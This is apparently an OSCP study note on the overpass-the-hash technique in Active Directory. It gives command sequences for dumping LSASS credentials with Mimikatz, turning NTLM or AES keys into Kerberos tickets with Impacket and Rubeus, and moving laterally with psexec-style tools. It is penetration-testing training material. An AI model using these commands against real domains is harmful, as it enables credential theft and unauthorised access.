# OverPass the Hash

## When

You have the **NTLM hash** of a user and want a Kerberos ticket instead of an NTLM logon. Useful when NTLM is disabled on the target, or when the target only accepts Kerberos.

## Goal

Turn the NTLM hash into a TGT, then use that ticket for lateral movement.

## How it works

The NTLM hash is the **RC4 key** of the account. Kerberos accepts it as proof of identity during pre-authentication, so you can request a TGT without knowing the password.

```text
NTLM hash  →  AS-REQ signed with RC4  →  TGT
```

> This is why it is also called **pass-the-key**. If RC4 is disabled in the domain, use the AES keys instead (`/aes256` in Mimikatz, `-aesKey` in Impacket).

### Difference from pass-the-hash

| | Authenticates with | Works when NTLM is disabled |
| --- | --- | --- |
| Pass the Hash | NTLM | no |
| OverPass the Hash | Kerberos | yes |

## From Windows (Mimikatz)

```powershell
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

> Get the NTLM hash of the target user from LSASS.

```text
sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:powershell
```

> Opens a **new PowerShell process** with the hash injected. `whoami` inside it still shows your original user: the token is the new one, the identity string is not.

### Inside the new session

```powershell
klist
```

> Empty at first: no ticket yet. The TGT is requested only when you touch a domain resource.

```powershell
net use \\<dc>.<domain>
klist
```

> The `net use` triggers the AS-REQ. `klist` now shows a TGT with `Server: krbtgt`.

> Any command that needs domain authentication works: `dir \\<host>\c$`, `net view \\<dc>`, or a tool that uses Kerberos.

## From Kali (Impacket)

```shell
impacket-getTGT <domain>/<user> -hashes :<ntlm> -dc-ip <dc-ip>
export KRB5CCNAME=<user>.ccache
```

> `getTGT` writes `<user>.ccache` in the current directory. The export is mandatory: `-k` reads the ticket from `KRB5CCNAME`.

```shell
impacket-psexec -k -no-pass <domain>/<user>@<host>.<domain>
impacket-wmiexec -k -no-pass <domain>/<user>@<host>.<domain>
```

> Use the **hostname**, not the IP: with an IP, Impacket falls back to NTLM and the ticket is ignored. Add the host to `/etc/hosts`.

```shell
impacket-getTGT <domain>/<user> -aesKey <aes256> -dc-ip <dc-ip>
```

> Pass-the-key variant, when RC4 is disabled and you have the AES256 key.

## From Windows (Rubeus)

```powershell
.\Rubeus.exe asktgt /user:<user> /rc4:<ntlm> /ptt
klist
```

> Requests the TGT and injects it in one step, no new process needed.

## Lateral movement

```shell
impacket-psexec -k -no-pass <domain>/<user>@<host>.<domain>
impacket-wmiexec -k -no-pass <domain>/<user>@<host>.<domain>
impacket-smbexec -k -no-pass <domain>/<user>@<host>.<domain>
```

```powershell
.\PsExec.exe \\<host>.<domain> cmd
```

> Any tool that uses Kerberos works. The account needs local admin on the target, exactly as with pass-the-hash.

## Common mistakes

```text
whoami shows the old user        → normal: the token changed, not the name
klist empty after sekurlsa::pth  → no TGT yet, trigger it with net use
Ticket ignored                   → connected by IP instead of hostname
-k -no-pass fails                → KRB5CCNAME not exported
RC4 disabled in the domain       → use the AES key instead
```

## Next

| Finding | Go to |
| --- | --- |
| TGT in memory | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| Need the hash first | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |
| NTLM works on the target | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Have `krbtgt` | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[Rubeus|Rubeus]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
